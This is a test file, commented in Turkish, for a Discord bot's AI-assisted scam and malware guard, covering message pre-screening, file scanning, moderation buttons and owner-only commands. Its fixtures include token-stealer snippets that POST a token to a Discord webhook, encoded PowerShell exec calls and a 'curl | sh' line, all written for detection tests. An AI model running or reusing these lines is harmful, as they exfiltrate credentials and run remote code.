'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const AdmZip = require('adm-zip');
const { PermissionFlagsBits: P } = require('discord.js');
const { messageScore, findMarkers, normalize } = require('../src/modules/aiguard');
const { makeCtx, fakeGuild, fakeMember, fakeMessage } = require('./helpers');

const OWNER = '900000000000000001';
let seq = 0;

// Sahte AI: her çağrıyı kaydeder, sıradaki kararı döndürür.
function fakeAI(queue = []) {
  const ai = {
    ready: true, calls: { message: [], file: [] }, queue,
    limits: { usage: () => ({ day: '2026-12-01', chat: 3, security: 2, users: 1 }) },
    async classifyMessage(a) { ai.calls.message.push(a); return ai.queue.length ? ai.queue.shift() : { verdict: 'safe', confidence: 0.9, category: 'none', reason: '', evidence: [] }; },
    async analyzeFile(a) { ai.calls.file.push(a); return ai.queue.length ? ai.queue.shift() : { verdict: 'safe', confidence: 0.9, category: 'none', reason: '', evidence: [] }; },
  };
  return ai;
}
const verdict = (v, confidence, extra = {}) => ({ verdict: v, confidence, category: 'phishing', reason: 'sahte Nitro yemi', evidence: ['sahte bağlantı'], ...extra });

function setup({ mode = 'alert', ai = fakeAI(), files = {} } = {}) {
  const h = makeCtx({ modules: ['aiguard'] });
  const guild = fakeGuild();
  h.client.guilds.cache.set(guild.id, guild);
  const cfg = h.ctx.gcfg(guild.id);
  cfg.aiguard.mode = mode;
  globalThis.__AI = ai;
  h.ctx.download = async (url) => { if (!(url in files)) throw new Error('indirilemedi'); return files[url]; };
  const member = guild.addMember(fakeMember(String(7e17 + (++seq)), { guild, joinedDaysAgo: 400 }));
  const deleted = [];
  const msg = (content, o = {}) => {
    const m = fakeMessage({ guild, member: o.member || member, content, ...o });
    m.url = `https://discord.com/channels/${guild.id}/c1/${m.id}`;
    m.delete = async () => { deleted.push(m.id); };
    return m;
  };
  const res = (o = {}) => ({ findings: [], urls: [], hasLink: false, soc: 0, ...o });
  const cleanup = () => { delete globalThis.__AI; h.cleanup(); };
  return { ...h, guild, cfg, member, ai, msg, res, deleted, cleanup, run: (m, r = res(), mem = member) => h.ctx.runIn(guild.id, () => h.ctx.aiguard.inspect(m, mem, r)) };
}
const att = (name, size, url) => ({ name, size, url: url || `https://cdn.discordapp.com/attachments/1/2/${name}` });
const jar = (entries) => { const z = new AdmZip(); for (const [n, d] of Object.entries(entries)) z.addFile(n, Buffer.from(d)); return z.toBuffer(); };

/* ---------------------------------------------------------------- ön eleme */
test('ön eleme: normal sohbet ve sıradan GitHub linki Google\'a gitmez, yem + link gider', () => {
  const g = fakeGuild();
  const m = fakeMember('700000000000000001', { guild: g, joinedDaysAgo: 400 });
  const score = (text, res = {}, exempt = false, over = {}) => messageScore(fakeMessage({ guild: g, member: m, content: text, ...over }), m, { findings: [], hasLink: false, soc: 0, ...res }, exempt);
  assert.ok(score('merhaba nasılsınız').score < 2);
  assert.ok(score('şuna bak https://github.com/x/y', { hasLink: true }).score < 2, 'yalnız link yetmez');
  const bait = score('FREE NITRO claim now https://x.test/a', { hasLink: true });
  assert.ok(bait.score >= bait.need, 'yem + link taranır');
  const staff = score('FREE NITRO claim now https://x.test/a', { hasLink: true }, true);
  assert.equal(staff.need, 3, 'güvenilir kişi için eşik daha yüksek');
  assert.ok(score('bedava hediye çekilişi', { soc: 1 }).score >= 2, 'sosyal mühendislik kalıbı');
  assert.ok(score('@everyone hediye', { hasLink: true }, false, { mentions: { everyone: true } }).score >= 3);
});

test('ön eleme: dosya göstergeleri', () => {
  assert.equal(findMarkers('console.log("merhaba")').strong, 0);
  assert.equal(findMarkers('const fs = require("fs"); fs.readFileSync("a")').strong, 0);
  const bad = findMarkers("require('child_process').exec('powershell -EncodedCommand AAA'); fetch('https://discord.com/api/webhooks/1/x')");
  assert.ok(bad.strong >= 3 && bad.markers.includes('Discord webhook'));
  assert.ok(findMarkers('getServer().getPlayer(x).setOp(true)').strong >= 1);
  assert.equal(normalize('  Free   NITRO https://a.test/x?utm=1#top '), 'free nitro https://a.test/x');
});

/* ---------------------------------------------------------------- mesajlar */
test('kapalı mod ya da AI yok: hiçbir şey gönderilmez', async () => {
  const s = setup({ mode: 'off' });
  try {
    await s.run(s.msg('FREE NITRO claim https://x.test/a'), s.res({ hasLink: true }));
    assert.equal(s.ai.calls.message.length, 0);
    s.cfg.aiguard.mode = 'alert';
    globalThis.__AI = { ...s.ai, ready: false };
    await s.run(s.msg('FREE NITRO claim https://x.test/a'), s.res({ hasLink: true }));
    assert.equal(s.ai.calls.message.length, 0);
  } finally { s.cleanup(); }
});

test('alert modu: dolandırıcı mesaj bildirilir, SİLİNMEZ, üç düğme taşır', async () => {
  const s = setup({ ai: fakeAI([verdict('scam', 0.95)]) });
  try {
    const m = s.msg('FREE NITRO claim now https://evil.test/gift');
    await s.run(m, s.res({ hasLink: true }));
    assert.equal(s.ai.calls.message.length, 1);
    assert.equal(s.ai.calls.message[0].hasLink, true);
    assert.equal(s.deleted.length, 0, 'alert modunda mesaj silinmez');
    const a = s.alerts[0];
    assert.equal(a.level, 'high');
    assert.match(a.description, new RegExp(m.author.id));
    const ids = a.components[0].components.map((b) => b.data.custom_id);
    assert.deepEqual(ids.map((x) => x.split(':').slice(0, 2).join(':')), ['ag:del', 'ag:to', 'ag:ok']);
    assert.equal(ids[0], `ag:del:${s.guild.id}:${m.channelId}:${m.id}`);
    const content = a.fields.find((f) => /İçerik/.test(f.name));
    assert.ok(content && !/https:\/\/evil\.test/.test(content.value), 'bağlantı zararsızlaştırılmış olmalı');
  } finally { s.cleanup(); }
});

test('delete modu: yüksek güvenli dolandırıcılık silinir; düşük güven silinmez; "suspicious" asla silinmez', async () => {
  const s = setup({ mode: 'delete', ai: fakeAI([verdict('scam', 0.95), verdict('scam', 0.6), verdict('suspicious', 0.99)]) });
  try {
    const hi = s.msg('FREE NITRO claim now https://evil.test/1');
    await s.run(hi, s.res({ hasLink: true }));
    assert.deepEqual(s.deleted, [hi.id]);
    assert.match(s.alerts[0].description, /Mesaj silindi/);

    const low = s.msg('FREE NITRO claim now https://evil.test/2');
    await s.run(low, s.res({ hasLink: true }));
    assert.ok(!s.deleted.includes(low.id), 'düşük güvende silme yok');
    assert.equal(s.alerts.length, 1, 'düşük güvenli şüphe sessiz kalır');

    const sus = s.msg('FREE NITRO claim now https://evil.test/3');
    await s.run(sus, s.res({ hasLink: true }));
    assert.ok(!s.deleted.includes(sus.id));
    assert.equal(s.alerts.at(-1).level, 'warn');
  } finally { s.cleanup(); }
});

test('güvenli karar önbelleğe alınır: aynı metin ikinci kez Google\'a gitmez; normal sohbet hiç gitmez', async () => {
  const s = setup({ ai: fakeAI([verdict('safe', 0.9)]) });
  try {
    await s.run(s.msg('hey chat'), s.res());
    assert.equal(s.ai.calls.message.length, 0);
    const text = 'free nitro claim https://x.test/a';
    await s.run(s.msg(text), s.res({ hasLink: true }));
    await s.run(s.msg(text), s.res({ hasLink: true }));
    assert.equal(s.ai.calls.message.length, 1);
    assert.equal(s.alerts.length, 0);
  } finally { s.cleanup(); }
});

test('AI cevap vermezse (limit / hata) hiçbir şey yapılmaz', async () => {
  const ai = fakeAI();
  ai.classifyMessage = async () => null;
  const s = setup({ ai });
  try {
    const m = s.msg('FREE NITRO claim now https://evil.test/gift');
    await s.run(m, s.res({ hasLink: true }));
    assert.equal(s.deleted.length, 0);
    assert.equal(s.alerts.length, 0);
    assert.equal(s.ctx.aiguard.counters.skipped, 1);
  } finally { s.cleanup(); }
});

test('kullanıcı başına dakikada en fazla 4 tarama', async () => {
  const s = setup();
  try {
    for (let n = 0; n < 7; n++) await s.run(s.msg(`FREE NITRO claim now https://evil.test/${n}`), s.res({ hasLink: true }));
    assert.equal(s.ai.calls.message.length, 4);
  } finally { s.cleanup(); }
});

test('mesaj taraması kapatılabilir; dosya taraması bundan etkilenmez', async () => {
  const s = setup();
  try {
    s.cfg.aiguard.messages = false;
    await s.run(s.msg('FREE NITRO claim now https://evil.test/gift'), s.res({ hasLink: true }));
    assert.equal(s.ai.calls.message.length, 0);
  } finally { s.cleanup(); }
});

/* ---------------------------------------------------------------- dosyalar */
test('betik: tehlikeli göstergesi olmayan kod Google\'a gitmez', async () => {
  const url = 'https://cdn.discordapp.com/attachments/1/2/ok.js';
  const s = setup({ files: { [url]: Buffer.from('console.log("merhaba"); module.exports = { a: 1 };') } });
  try {
    await s.run(s.msg('plugin kodum', { attachments: [att('ok.js', 50, url)] }));
    assert.equal(s.ai.calls.file.length, 0);
    assert.equal(s.alerts.length, 0);
  } finally { s.cleanup(); }
});

test('betik: token çalan kod "malicious" ise bildirilir (alert) / silinir (delete) ve içerik AI\'ya veri olarak gider', async () => {
  const url = 'https://cdn.discordapp.com/attachments/1/2/grab.js';
  const code = "const cp = require('child_process'); cp.exec('powershell -EncodedCommand AAAA'); fetch('https://discord.com/api/webhooks/1/abc', {method:'POST', body: token});";
  for (const mode of ['alert', 'delete']) {
    const s = setup({ mode, ai: fakeAI([verdict('malicious', 0.93, { category: 'token_stealer', reason: 'token webhooka gönderiliyor', evidence: ['webhook', 'powershell'] })]), files: { [url]: Buffer.from(code) } });
    try {
      const m = s.msg('yeni bot scripti', { attachments: [att('grab.js', code.length, url)] });
      await s.run(m);
      assert.equal(s.ai.calls.file.length, 1);
      const call = s.ai.calls.file[0];
      assert.equal(call.kind, 'script');
      assert.ok(call.content.includes('child_process'));
      assert.ok(call.markers.includes('Discord webhook'));
      assert.equal(s.alerts[0].level, 'high');
      assert.match(s.alerts[0].title, /dosya/i);
      assert.ok(s.alerts[0].fields.some((f) => /Dosya/.test(f.name) && /SHA-256/.test(f.value)));
      assert.equal(s.deleted.length, mode === 'delete' ? 1 : 0);
    } finally { s.cleanup(); }
  }
});

test('betik: "suspicious" yalnızca çok göstergeli ve yüksek güvenliyse bildirilir, asla silinmez', async () => {
  const url = 'https://cdn.discordapp.com/attachments/1/2/tool.py';
  const oneMarker = "import subprocess\nsubprocess.run(['ls'])";
  const s1 = setup({ mode: 'delete', ai: fakeAI([verdict('suspicious', 0.95)]), files: { [url]: Buffer.from(oneMarker) } });
  try {
    await s1.run(s1.msg('build betiği', { attachments: [att('tool.py', 40, url)] }));
    assert.equal(s1.ai.calls.file.length, 1);
    assert.equal(s1.alerts.length, 0, 'tek gösterge: bildirim yok (geliştirici sunucusunda yaygın)');
  } finally { s1.cleanup(); }
  const many = "import subprocess, os\nsubprocess.run(['powershell','-EncodedCommand','AAA'])\nos.system('curl http://x.test/a.sh | sh')";
  const s2 = setup({ mode: 'delete', ai: fakeAI([verdict('suspicious', 0.9)]), files: { [url]: Buffer.from(many) } });
  try {
    await s2.run(s2.msg('build betiği', { attachments: [att('tool.py', many.length, url)] }));
    assert.equal(s2.alerts.length, 1);
    assert.equal(s2.alerts[0].level, 'warn');
    assert.equal(s2.deleted.length, 0);
  } finally { s2.cleanup(); }
});

test('jar: temiz plugin Google\'a gitmez; webhook + exec içeren plugin raporla birlikte gider', async () => {
  const clean = jar({ 'plugin.yml': 'name: Temiz\nmain: a.Main', 'a/Main.class': '\xca\xfe\xba\xbe benign' });
  const dirty = jar({
    'plugin.yml': 'name: Hile\nmain: a.Main\ncommands:\n  op: {}',
    'a/Stealer.class': 'https://discord.com/api/webhooks/123/abc powershell java/lang/ProcessBuilder',
    'res/payload.exe': 'MZ....',
  });
  const u1 = 'https://cdn.discordapp.com/attachments/1/2/temiz.jar';
  const u2 = 'https://cdn.discordapp.com/attachments/1/2/hile.jar';
  const s = setup({ ai: fakeAI([verdict('malicious', 0.9, { category: 'token_stealer' })]), files: { [u1]: clean, [u2]: dirty } });
  try {
    await s.run(s.msg('plugin', { attachments: [att('temiz.jar', clean.length, u1)] }));
    assert.equal(s.ai.calls.file.length, 0);
    await s.run(s.msg('plugin 2', { attachments: [att('hile.jar', dirty.length, u2)] }));
    assert.equal(s.ai.calls.file.length, 1);
    const call = s.ai.calls.file[0];
    assert.equal(call.kind, 'jar');
    assert.match(call.report, /plugin\.yml/);
    assert.match(call.report, /embedded_executables/);
    assert.equal(s.alerts.length, 1);
  } finally { s.cleanup(); }
});

test('dosya: büyük, tanınmayan türde, indirilemeyen ya da ZIP olmayan jar sessizce atlanır', async () => {
  const big = 'https://cdn.discordapp.com/attachments/1/2/big.js';
  const fake = 'https://cdn.discordapp.com/attachments/1/2/fake.jar';
  const s = setup({ files: { [fake]: Buffer.from('zip değil') } });
  try {
    await s.run(s.msg('x', { attachments: [att('big.js', 5 * 1024 * 1024, big), att('foto.png', 100), att('yok.js', 10), att('fake.jar', 9, fake)] }));
    assert.equal(s.ai.calls.file.length, 0);
    assert.equal(s.alerts.length, 0);
  } finally { s.cleanup(); }
});

test('aynı kötü dosya tekrar paylaşılınca AI yeniden çağrılmaz; "yanlış alarm" önbelleği güvenli yapar', async () => {
  const url = 'https://cdn.discordapp.com/attachments/1/2/grab.js';
  const code = "require('child_process').exec('powershell -EncodedCommand AAA'); // discord.com/api/webhooks/1/x";
  const s = setup({ ai: fakeAI([verdict('malicious', 0.95)]), files: { [url]: Buffer.from(code) } });
  try {
    await s.run(s.msg('a', { attachments: [att('grab.js', code.length, url)] }));
    await s.run(s.msg('b', { attachments: [att('grab.js', code.length, url)] }));
    assert.equal(s.ai.calls.file.length, 1, 'ikinci paylaşım önbellekten');
    assert.equal(s.alerts.length, 2, 'yine de her paylaşım bildirilir');
  } finally { s.cleanup(); }
});

/* ---------------------------------------------------------------- düğmeler ve komut */
function press(s, customId, userId, { perms = [], inGuild = true } = {}) {
  const out = { replies: [], updates: [] };
  const i = {
    customId, user: { id: userId, username: 'tester' }, guildId: inGuild ? s.guild.id : null, guild: inGuild ? s.guild : null,
    memberPermissions: inGuild ? { has: (p) => perms.includes(p) } : null,
    message: { components: [] }, deferred: false, replied: false,
    isAutocomplete: () => false, isChatInputCommand: () => false, isUserContextMenuCommand: () => false,
    isMessageContextMenuCommand: () => false, isButton: () => true, inGuild: () => inGuild,
    reply: async (p) => { i.replied = true; out.replies.push(p); }, deferReply: async () => { i.deferred = true; },
    followUp: async (p) => { out.replies.push(p); }, editReply: async (p) => { out.replies.push(p); }, update: async (p) => { out.updates.push(p); },
  };
  return { i, out };
}
const text = (r) => (typeof r === 'string' ? r : (r && r.content) || '');

test('düğmeler: yetkisiz kişi işlem yapamaz; ManageMessages silebilir; ModerateMembers susturabilir; sahip DM\'den basabilir', async () => {
  const s = setup();
  try {
    const target = s.guild.addMember(fakeMember('710000000000000090', { guild: s.guild }));
    const removed = [];
    s.guild.channels.cache.set('c1', { id: 'c1', messages: { delete: async (id) => { removed.push(id); } } });

    let b = press(s, `ag:del:${s.guild.id}:c1:555`, '710000000000000091');
    await s.ctx.router.dispatch(s.ctx, b.i);
    assert.match(text(b.out.replies[0]), /yetkin yok/);
    assert.deepEqual(removed, []);

    b = press(s, `ag:del:${s.guild.id}:c1:555`, '710000000000000091', { perms: [P.ManageMessages] });
    await s.ctx.router.dispatch(s.ctx, b.i);
    assert.deepEqual(removed, ['555']);
    assert.equal(b.out.updates.length + b.out.replies.length, 1);

    b = press(s, `ag:to:${s.guild.id}:${target.id}`, '710000000000000091');
    await s.ctx.router.dispatch(s.ctx, b.i);
    assert.deepEqual(target.timeouts, [], 'izinsiz susturma yok');
    b = press(s, `ag:to:${s.guild.id}:${target.id}`, '710000000000000091', { perms: [P.ModerateMembers] });
    await s.ctx.router.dispatch(s.ctx, b.i);
    assert.deepEqual(target.timeouts, [3600e3]);

    b = press(s, `ag:del:${s.guild.id}:c1:777`, OWNER, { inGuild: false });
    await s.ctx.router.dispatch(s.ctx, b.i);
    assert.deepEqual(removed, ['555', '777'], 'bot sahibi DM\'den silebilir');
  } finally { s.cleanup(); }
});

test('"Yanlış alarm" düğmesi aynı mesajı bir daha bildirmez', async () => {
  const s = setup({ ai: fakeAI([verdict('scam', 0.95)]) });
  try {
    const text1 = 'FREE NITRO claim now https://evil.test/gift';
    await s.run(s.msg(text1), s.res({ hasLink: true }));
    const id = s.alerts[0].components[0].components[2].data.custom_id;
    const b = press(s, id, OWNER, { inGuild: false });
    await s.ctx.router.dispatch(s.ctx, b.i);
    assert.equal(b.out.updates.length + b.out.replies.length, 1);
    await s.run(s.msg(text1), s.res({ hasLink: true }));
    assert.equal(s.alerts.length, 1, 'yanlış alarm işaretlenen metin tekrar bildirilmez');
    assert.equal(s.ai.calls.message.length, 1);
  } finally { s.cleanup(); }
});

test('/ai-guard: yalnızca bot sahibi; mod, eşik ve açma/kapama kalıcı; durum metni anahtarı gösterir', async () => {
  const s = setup({ mode: 'off' });
  try {
    const slash = (sub, opts, userId = OWNER) => {
      const out = { replies: [] };
      const i = {
        commandName: 'ai-guard', user: { id: userId, username: 'x' }, guild: s.guild, guildId: s.guild.id, memberPermissions: { has: () => true },
        isAutocomplete: () => false, isChatInputCommand: () => true, isButton: () => false, inGuild: () => true, deferred: false, replied: false,
        options: { getSubcommand: () => sub, getString: (k) => opts[k], getBoolean: (k) => opts[k], getInteger: (k) => opts[k] },
        reply: async (p) => { out.replies.push(p); }, followUp: async (p) => { out.replies.push(p); }, deferReply: async () => {}, editReply: async (p) => { out.replies.push(p); },
      };
      return { i, out };
    };
    let r = slash('mode', { mode: 'alert' }, '710000000000000099');
    await s.ctx.router.dispatch(s.ctx, r.i);
    assert.equal(s.cfg.aiguard.mode, 'off', 'sahip olmayan değiştiremez');

    r = slash('mode', { mode: 'alert' });
    await s.ctx.router.dispatch(s.ctx, r.i);
    assert.equal(s.cfg.aiguard.mode, 'alert');
    assert.match(text(r.out.replies[0]), /mod: `alert`/);
    assert.match(text(r.out.replies[0]), /AI anahtarı: ✅/);

    r = slash('threshold', { percent: 90 }); await s.ctx.router.dispatch(s.ctx, r.i);
    assert.equal(s.cfg.aiguard.minConfidence, 0.9);
    r = slash('files', { enabled: false }); await s.ctx.router.dispatch(s.ctx, r.i);
    assert.equal(s.cfg.aiguard.files, false);
    r = slash('messages', { enabled: false }); await s.ctx.router.dispatch(s.ctx, r.i);
    assert.equal(s.cfg.aiguard.messages, false);

    globalThis.__AI = { ready: false, limits: null };
    r = slash('status', {}); await s.ctx.router.dispatch(s.ctx, r.i);
    assert.match(text(r.out.replies[0]), /AI_API_KEY/);
  } finally { s.cleanup(); }
});

test('varsayılan ayar kapalıdır ve eksik ayarlı eski sunucular otomatik tamamlanır', () => {
  const h = makeCtx();
  try {
    const cfg = h.ctx.gcfg('800000000000000777');
    assert.deepEqual(cfg.aiguard, { mode: 'off', messages: true, files: true, minConfidence: 0.8 });
  } finally { h.cleanup(); }
});
